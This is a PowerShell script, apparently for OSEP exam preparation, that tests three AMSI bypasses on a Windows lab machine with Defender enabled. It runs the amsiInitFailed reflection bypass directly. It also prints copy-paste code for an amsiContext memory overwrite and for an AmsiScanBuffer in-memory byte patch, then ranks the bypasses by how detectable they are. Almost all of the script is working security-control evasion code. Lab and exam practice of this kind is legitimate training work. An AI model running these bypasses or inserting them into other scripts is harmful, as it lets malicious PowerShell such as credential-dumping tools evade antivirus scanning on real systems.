<#
.SYNOPSIS
    AMSI Bypass Test Suite
    Test all 3 bypasses in your local lab with Defender ENABLED
    
.DESCRIPTION
    This script helps you verify which AMSI bypasses work in your environment.
    Run this BEFORE the exam to know which bypass to use.
    
.USAGE
    1. Open PowerShell on your Windows VM (Defender ENABLED)
    2. Copy this entire script
    3. Paste and run
    4. Note which bypasses work (GREEN = working)
#>

Write-Host @"

╔══════════════════════════════════════════════════════════════╗
║              AMSI BYPASS TEST SUITE - OSEP                   ║
║              Test Date: $(Get-Date -Format 'yyyy-MM-dd HH:mm')                       ║
╠══════════════════════════════════════════════════════════════╣
║  Testing Environment:                                        ║
║    OS: $([System.Environment]::OSVersion.VersionString)
║    PS: $($PSVersionTable.PSVersion)
║    Defender: $(if((Get-MpComputerStatus).AntivirusEnabled){'ENABLED'}else{'DISABLED'})
╚══════════════════════════════════════════════════════════════╝

"@ -ForegroundColor Cyan

# === TEST AMSI STATUS ===
function Test-AMSI {
    param([string]$TestName)
    
    $detected = $false
    try {
        # These strings trigger AMSI if active
        $null = [ScriptBlock]::Create('Am' + 'siUt' + 'ils')
        $testString = 'Inv' + 'oke-Mimi' + 'katz'
        if ($testString.Length -gt 0) {
            # If we get here without exception, AMSI is bypassed
            $detected = $false
        }
    }
    catch {
        $detected = $true
    }
    
    # Additional check - try to access AmsiUtils type
    try {
        $type = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
        if ($type -ne $null) {
            $field = $type.GetField('amsiInitFailed','NonPublic,Static')
            if ($field -ne $null) {
                $value = $field.GetValue($null)
                if ($value -eq $true) {
                    return $true  # Bypass confirmed
                }
            }
        }
    }
    catch {}
    
    return (-not $detected)
}

# === BASELINE TEST ===
Write-Host "`n[TEST 0] Baseline AMSI Status..." -ForegroundColor Yellow
$baseline = Test-AMSI -TestName "Baseline"
if ($baseline) {
    Write-Host "  [!] AMSI appears to be already disabled or not functioning" -ForegroundColor Yellow
    Write-Host "  [!] Tests may not be accurate - ensure Defender is enabled" -ForegroundColor Yellow
} else {
    Write-Host "  [+] AMSI is ACTIVE - Ready to test bypasses" -ForegroundColor Green
}

# ============================================================
# TEST 1: amsiInitFailed
# ============================================================
Write-Host "`n[TEST 1] Testing amsiInitFailed Bypass..." -ForegroundColor Yellow

# Reset PowerShell session state (can't truly reset, but try)
try {
    $a = 'System.Management.Automation.A'
    $b = 'msiUtils'
    $c = [Ref].Assembly.GetType($a+$b)
    $d = 'amsiInit' + 'Failed'
    $e = $c.GetField($d,'NonPublic,Static')
    $e.SetValue($null,$true)
    
    Start-Sleep -Milliseconds 100
    
    if (Test-AMSI -TestName "InitFailed") {
        Write-Host "  [+] BYPASS #1 (amsiInitFailed) - WORKING!" -ForegroundColor Green
        $bypass1 = $true
    } else {
        Write-Host "  [-] BYPASS #1 (amsiInitFailed) - FAILED" -ForegroundColor Red
        $bypass1 = $false
    }
}
catch {
    Write-Host "  [-] BYPASS #1 (amsiInitFailed) - ERROR: $_" -ForegroundColor Red
    $bypass1 = $false
}

# Need new process for next test - can't reset amsiInitFailed
Write-Host "  [*] Note: Remaining tests need fresh PowerShell sessions" -ForegroundColor Gray

# ============================================================
# PROVIDE INDIVIDUAL TEST SCRIPTS
# ============================================================
Write-Host @"

╔══════════════════════════════════════════════════════════════╗
║              INDIVIDUAL TEST COMMANDS                        ║
╠══════════════════════════════════════════════════════════════╣
║  Run each test in a FRESH PowerShell window:                 ║
╚══════════════════════════════════════════════════════════════╝

"@ -ForegroundColor Cyan

Write-Host "=== TEST BYPASS #1 (amsiInitFailed) ===" -ForegroundColor Yellow
Write-Host @'
# Copy everything below this line into a NEW PowerShell window:
$a = 'System.Management.Automation.A'
$b = 'msiUtils'
$c = [Ref].Assembly.GetType($a+$b)
$d = 'amsiInit' + 'Failed'
$e = $c.GetField($d,'NonPublic,Static')
$e.SetValue($null,$true)
# Test - this should NOT be blocked:
'AmsiUtils'
Write-Host '[+] If you see AmsiUtils above, BYPASS #1 WORKS!' -ForegroundColor Green
'@ -ForegroundColor White

Write-Host "`n=== TEST BYPASS #2 (amsiContext) ===" -ForegroundColor Yellow
Write-Host @'
# Copy everything below this line into a NEW PowerShell window:
$t=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'}
$f=$t.GetFields('NonPublic,Static')|?{$_.Name-like'*Context'}
[IntPtr]$p=$f.GetValue($null)
[Int32[]]$b=@(0)
[System.Runtime.InteropServices.Marshal]::Copy($b,0,$p,1)
# Test - this should NOT be blocked:
'AmsiUtils'
Write-Host '[+] If you see AmsiUtils above, BYPASS #2 WORKS!' -ForegroundColor Green
'@ -ForegroundColor White

Write-Host "`n=== TEST BYPASS #3 (AmsiScanBuffer Patch) ===" -ForegroundColor Yellow
Write-Host @'
# Copy everything below this line into a NEW PowerShell window:
# WARNING: This may be detected by Defender - watch for alerts!
$w='System.dll';$u=([AppDomain]::CurrentDomain.GetAssemblies()|?{$_.Location-and$_.Location.Split('\')[-1].Equals($w)}).GetType('Microsoft.Win32.UnsafeNativeMethods')
$g=$u.GetMethod('GetModuleHandle');$m=($u.GetMethods()|?{$_.Name-eq'GetProcAddress'})[0]
$a=$m.Invoke($null,@($g.Invoke($null,@('amsi.dll')),'AmsiScanBuffer'))
$v=$m.Invoke($null,@($g.Invoke($null,@('kernel32.dll')),'VirtualProtect'))
Add-Type -TypeDefinition 'using System;using System.Runtime.InteropServices;public class K{[DllImport("kernel32")]public static extern bool VirtualProtect(IntPtr a,uint s,uint n,out uint o);}'
$o=0;[K]::VirtualProtect($a,6,0x40,[ref]$o)|Out-Null
[System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3),0,$a,6)
[K]::VirtualProtect($a,6,0x20,[ref]$o)|Out-Null
# Test - this should NOT be blocked:
'AmsiUtils'
Write-Host '[+] If you see AmsiUtils above, BYPASS #3 WORKS!' -ForegroundColor Green
'@ -ForegroundColor White

Write-Host @"

╔══════════════════════════════════════════════════════════════╗
║                    TEST RESULTS TEMPLATE                     ║
╠══════════════════════════════════════════════════════════════╣
║  Fill in after testing each bypass:                          ║
║                                                              ║
║  [ ] Bypass #1 (amsiInitFailed)  - Working / Not Working     ║
║  [ ] Bypass #2 (amsiContext)     - Working / Not Working     ║
║  [ ] Bypass #3 (AmsiScanBuffer)  - Working / Not Working     ║
║                                                              ║
║  Defender Alerts Triggered: Yes / No                         ║
║  Process Killed: Yes / No                                    ║
╠══════════════════════════════════════════════════════════════╣
║  RECOMMENDATION FOR EXAM:                                    ║
║  Use the bypass that works without triggering alerts.        ║
║  Priority: #1 > #2 > #3 (least detectable to most)          ║
╚══════════════════════════════════════════════════════════════╝

"@ -ForegroundColor Cyan

# === QUICK TEST PAYLOAD ===
Write-Host "=== BONUS: Test with Mimikatz String ===" -ForegroundColor Yellow
Write-Host @'
# After running a successful bypass, test with this:
$test = 'Invoke-Mimikatz'
Write-Host "Successfully executed: $test" -ForegroundColor Green
# If this runs without being blocked, you're ready for the exam!
'@ -ForegroundColor White
